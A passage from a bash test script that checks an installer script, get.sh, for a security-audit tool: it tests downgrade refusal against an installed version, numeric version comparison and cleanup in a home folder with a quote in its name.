        bad "get.sh downgrade checks: ${g12:-0}${g13:-0}${g14:-0} (want 111): $(tr '\n' ' ' < "$G/out.txt")"
    fi
    # The app installed with --install counts too (here in $G/installed in
    # place of /usr/local/libexec/bazzite-sec-audit): a newer one there
    # refuses an older "latest", named with its folder; --version takes it.
    sed "s#/usr/local/libexec/bazzite-sec-audit#$G/installed#" "$G/get.sh" > "$G/get-i.sh"; chmod a+r "$G/get-i.sh"
    mkdir -p "$G/installed"; printf 'readonly SCRIPT_VERSION="10.1.0"\n' > "$G/installed/bazzite-sec-audit.sh"; chmod -R a+rX "$G/installed"
    echo old > "$D/.got-by-get-sh"
    ! runuser -u "$U" -- env HOME="$G/home" PATH="$G/bin:$PATH" bash "$G/get-i.sh" --download-only < /dev/null > "$G/out.txt" 2>&1 \
        && grep -q "older than the 10.1.0 in $G/installed" "$G/out.txt" && [[ "$(cat "$D/.got-by-get-sh")" == old ]] && g15=1
    runuser -u "$U" -- env HOME="$G/home" PATH="$G/bin:$PATH" bash "$G/get-i.sh" --download-only --version 9.9.9 < /dev/null > "$G/out.txt" 2>&1 \
        && [[ "$(cat "$D/.got-by-get-sh")" == 9.9.9 ]] && g16=1
    # An installed app older than the release is no reason to refuse it.
    printf 'readonly SCRIPT_VERSION="9.9.8"\n' > "$G/installed/bazzite-sec-audit.sh"
    runuser -u "$U" -- env HOME="$G/home" PATH="$G/bin:$PATH" bash "$G/get-i.sh" --download-only < /dev/null > "$G/out.txt" 2>&1 && g17=1
    rm -rf "$G/installed"
    if [[ ${g15:-0}${g16:-0}${g17:-0} == 111 ]]; then
        ok "get.sh counts the installed app's version for a latest release"
    else
        bad "get.sh installed-app downgrade checks: ${g15:-0}${g16:-0}${g17:-0} (want 111): $(tr '\n' ' ' < "$G/out.txt")"
    fi
    # Versions compare number by number: 2, 3 or 4 parts, leading zeros.
    gold=0
    # shellcheck source=/dev/null
    ( source <(sed -n '/^    _older() {/,/^    }$/p' "$GET")
      _older 1.2 1.10 && ! _older 1.10 1.9 && _older 1.2 1.2.1 && ! _older 1.2.1 1.2 && ! _older 1.0 1.0.0 && ! _older 1.0.0 1.0 \
        && _older 1.0.0 1.0.1 && _older 1.2.3.4 1.2.3.5 && ! _older 1.2.3.10 1.2.3.9 && _older 1.2.3 1.2.3.1 \
        && _older 1.08 1.9 && ! _older 1.010 1.9 && ! _older 01.0 1.0 && ! _older 1.0 01.0 && _older 0009.9.9 10.0.0 \
        && [[ "$(type -t _older)" == function ]] ) && gold=1
    [[ $gold -eq 1 ]] && ok "get.sh compares versions by number (2-4 parts, leading zeros)" || bad "get.sh _older comparisons"
    # A home folder with a single quote in its name: placed, and the temporary folder is still cleaned up.
    QH="$G/it's home"; mkdir -p "$QH"; chown "$U" "$QH"
    if runuser -u "$U" -- env HOME="$QH" PATH="$G/bin:$PATH" bash "$G/get.sh" --download-only < /dev/null > "$G/out.txt" 2>&1 \
       && [[ "$(cat "$QH/bazzite-sec-audit/.got-by-get-sh" 2>/dev/null)" == 9.9.9 && -z "$(find "$QH" -maxdepth 1 -name '.bazzite-sec-audit-get.*')" ]]; then
        ok "get.sh works and cleans up in a home folder with a single quote in its name"
    else
        bad "get.sh in a home with a quote: $(tr '\n' ' ' < "$G/out.txt"); left: $(find "$QH" -maxdepth 1 | tr '\n' ' ')"
    fi
else
    echo "  ssh-keygen is missing: the get.sh checks cannot run"
fi

echo
rm -rf -- "$RW"
echo "passed: $PASS  failed: $FAIL   (work dir: $W)"
[[ $FAIL -eq 0 ]]
